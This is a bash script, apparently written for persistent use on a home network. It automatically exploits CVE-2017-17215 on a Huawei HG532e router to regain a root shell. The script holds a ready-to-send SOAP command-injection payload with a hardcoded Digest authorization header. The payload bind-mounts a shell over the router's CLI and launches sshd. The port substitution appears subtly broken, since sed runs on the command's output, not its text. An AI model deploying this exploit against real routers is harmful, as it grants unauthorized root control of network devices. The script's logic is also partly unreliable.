#!/bin/bash
# Re-establish a root shell on a Huawei HG532e after a reboot.
#
# The router keeps nothing persistent, so this runs on an always-on LAN host:
# if the shell port is closed, it sends one atomic CVE-2017-17215 payload that
# writes /var/cli.sh, makes it executable, bind-mounts it over /bin/cli and
# starts /bin/sshd on SHELL_PORT.
#
# Requirements, learned the hard way:
#   * the script must be chmod 755 before the mount, or sshd falls back to the ATP CLI
#   * the write, mount and sshd start must happen in the SAME injection so they
#     share the mount namespace
#
# Install: /usr/local/bin/hg532-root.sh + the systemd unit/timer in this directory.
set -u

ROUTER="${ROUTER:-192.168.1.1}"
SHELL_PORT="${SHELL_PORT:-2222}"
SSID="${SSID:-DJAWEB_74819}"
WIFI_IF="${WIFI_IF:-wlp2s0}"
LOG="${LOG:-/var/log/hg532-root.log}"

log() { echo "$(date -u +%FT%TZ) $*" >> "$LOG"; }

[ -f /etc/hg532/off ] && exit 0

# Make sure this host is on the router's LAN segment.
if ! wpa_cli -i "$WIFI_IF" status 2>/dev/null | grep -q "^ssid=$SSID$"; then
    ID=$(wpa_cli -i "$WIFI_IF" list_networks 2>/dev/null |
         awk -F'\t' -v s="$SSID" '$2==s {print $1; exit}')
    if [ -n "${ID:-}" ]; then
        wpa_cli -i "$WIFI_IF" select_network "$ID" >/dev/null 2>&1
        sleep 6
    fi
fi

if timeout 2 bash -c "echo > /dev/tcp/$ROUTER/$SHELL_PORT" 2>/dev/null; then
    exit 0
fi

URL="http://$ROUTER:37215/ctrlt/DeviceUpgrade_1"
curl -s -m 3 -o /dev/null "$URL" 2>/dev/null || { log "37215 unreachable"; exit 0; }

# Precomputed Digest from the public CVE-2017-17215 PoC (username dslf-config).
AUTH='Authorization: Digest username=dslf-config, realm=HuaweiHomeGateway, nonce=88645cefb1f9ede0e336e3569d75ee30, uri=/ctrlt/DeviceUpgrade_1, response=3612f843a42db38f48f59d2a3597e19c, algorithm=MD5, qop=auth, nc=00000001, cnonce=248d1a2560100669'

read -r -d '' PAYLOAD <<'SH'
$(/bin/sh -c 'echo "#!/bin/sh" > /var/cli.sh;
echo "export PATH=/bin:/sbin:/usr/bin:/usr/sbin" >> /var/cli.sh;
echo "exec /bin/sh" >> /var/cli.sh;
chmod 755 /var/cli.sh;
/bin/mount --bind /var/cli.sh /bin/cli;
/bin/sshd -p __PORT__' | sed "s/__PORT__/$SHELL_PORT/g")
SH

BODY="<?xml version=\"1.0\" ?><s:Envelope xmlns:s=\"http://schemas.xmlsoap.org/soap/envelope/\" s:encodingStyle=\"http://schemas.xmlsoap.org/soap/encoding/\"><s:Body><u:Upgrade xmlns:u=\"urn:www-huawei-com:service:DeviceUpgrade:1\"><NewDownloadURL>http://127.0.0.1:9/fw.bin</NewDownloadURL><NewStatusURL>${PAYLOAD}</NewStatusURL></u:Upgrade></s:Body></s:Envelope>"

curl -s -m 12 -H "$AUTH" -H 'Content-Type: text/xml' --data "$BODY" "$URL" -o /dev/null
sleep 2

if timeout 2 bash -c "echo > /dev/tcp/$ROUTER/$SHELL_PORT" 2>/dev/null; then
    log "root shell re-established on $ROUTER:$SHELL_PORT"
else
    log "failed to re-establish on $ROUTER:$SHELL_PORT"
fi
